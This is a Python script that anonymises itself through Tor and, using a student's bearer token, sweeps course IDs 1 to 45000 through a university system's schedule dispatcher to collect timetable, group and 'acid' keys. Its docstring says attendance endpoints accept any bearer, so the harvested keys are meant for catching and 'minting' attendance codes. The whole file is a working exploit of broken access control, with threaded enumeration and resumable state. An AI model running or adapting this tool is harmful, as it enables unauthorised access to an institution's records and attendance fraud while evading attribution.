#!/usr/bin/env python3
"""
acid_catalog_sweep.py — enumerate 2026/1 course offerings via the Redis
dispatcher (redis-get-course-schedule), collecting the (courseid, subject,
group id, acid, teacher, time, room) map = the university timetable + the
acid/gid keys for the oid hunt. Any bearer; read-only; resumable.

getGroupOrolts/getGroupAttendance are (acid,groupid)-keyed and open to ANY
bearer (priv_hash ignored — random-UUID test). So once a group's lesson gets
an orolt, scanning this catalog + those endpoints catches the oid -> mint.
"""
import json
import sys
import threading
import time
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path

sys.path.insert(0, str(Path(__file__).parent))
import ghost
from sisi import Client

ROOT = Path(__file__).parent
OUT = ROOT / "acid_catalog.jsonl"
STATE = ROOT / "acid_sweep_state.json"
LO, HI = 1, 45000
STEP = 1          # full dense pass
WORKERS = 10


def main():
    ghost.activate("tor")
    stud = json.load(open(ROOT / "auth_data.json"))
    state = json.loads(STATE.read_text()) if STATE.exists() else {}
    claimed = set(state.keys())
    lock = threading.Lock()
    done = [0]
    hits = [0]
    t0 = time.time()

    def worker(_sid):
        sess = ghost.session()
        c = Client(token=stud["access_token"], session=sess)
        nxt = [LO]
        while True:
            with lock:
                cid = nxt[0]
                nxt[0] += STEP
            if cid > HI:
                return
            if str(cid) in claimed:
                continue
            claimed.add(str(cid))
            cls = "miss"
            try:
                sch = c.dispatch("redis-get-course-schedule", courseid=cid, curid=0)
                if sch:
                    g = sch[0]
                    rec = {"ts": time.strftime("%Y-%m-%d %H:%M:%S"), "courseid": cid,
                           "subjectid": g.get("subjectid"), "subjectm": g.get("subjectm"),
                           "credit": g.get("credit"), "groups": []}
                    for gg in g.get("groups") or []:
                        scheds = []
                        for sd in gg.get("scheds") or []:
                            scheds.append({"acid": sd.get("acid"), "hid": sd.get("hid"),
                                           "c": sd.get("c"), "w": sd.get("w"), "t": sd.get("t"),
                                           "d": sd.get("d"), "e": sd.get("e"), "eid": sd.get("eid"),
                                           "r": sd.get("r"), "cnt": sd.get("cnt"), "ch": sd.get("ch")})
                        rec["groups"].append({"gid": gg.get("id"), "t": gg.get("t"),
                                              "tdesc": gg.get("tdesc"), "scheds": scheds})
                    with lock:
                        hits[0] += 1
                    with open(OUT, "a") as f:
                        f.write(json.dumps(rec, ensure_ascii=False) + "\n")
                    cls = "hit"
                    if hits[0] % 10 == 0:
                        print(f"🎯 {cid}: {g.get('subjectid')} {str(g.get('subjectm'))[:22]} "
                              f"(hits={hits[0]})", flush=True)
                elif sch == []:
                    cls = "miss"
                else:
                    cls = "odd"
            except KeyError:
                cls = "odd"      # partial/invalid offering record
            except Exception as e:
                cls = f"err:{type(e).__name__}"
            with lock:
                state[str(cid)] = cls
                done[0] += 1
                if done[0] % 2000 == 0:
                    el = time.time() - t0
                    print(f"[{time.strftime('%H:%M:%S')}] {done[0]} probed "
                          f"({done[0]/el:.1f}/s) hits={hits[0]}", flush=True)
                    STATE.write_text(json.dumps(state))

    with ThreadPoolExecutor(max_workers=WORKERS) as ex:
        list(ex.map(worker, range(WORKERS)))
    STATE.write_text(json.dumps(state))
    print(f"DONE {LO}..{HI} step {STEP}: {done[0]} probed, hits={hits[0]}", flush=True)


if __name__ == "__main__":
    main()
